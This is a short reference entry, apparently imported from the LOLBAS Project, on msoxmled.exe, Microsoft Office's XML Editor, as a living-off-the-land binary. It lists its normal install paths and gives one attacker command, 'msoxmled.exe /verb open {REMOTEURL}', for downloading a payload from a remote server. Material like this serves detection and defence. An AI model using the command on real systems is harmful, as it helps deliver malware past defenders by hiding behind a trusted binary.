---
title: "msoxmled.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# msoxmled.exe

Microsoft Office XML Editor, used to handle XML documents in Microsoft Office.

## How attackers use it
- **Download** (T1105): Downloads payload from remote server using the Microsoft Office XML Editor.
  `msoxmled.exe /verb open {REMOTEURL}`

## Normal locations
- `C:\Program Files\Microsoft Office\root\vfs\ProgramFilesCommonX64\Microsoft Shared\Office16\msoxmled.exe`
- `C:\Program Files (x86)\Common Files\Microsoft Shared\OFFICE14\msoxmled.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
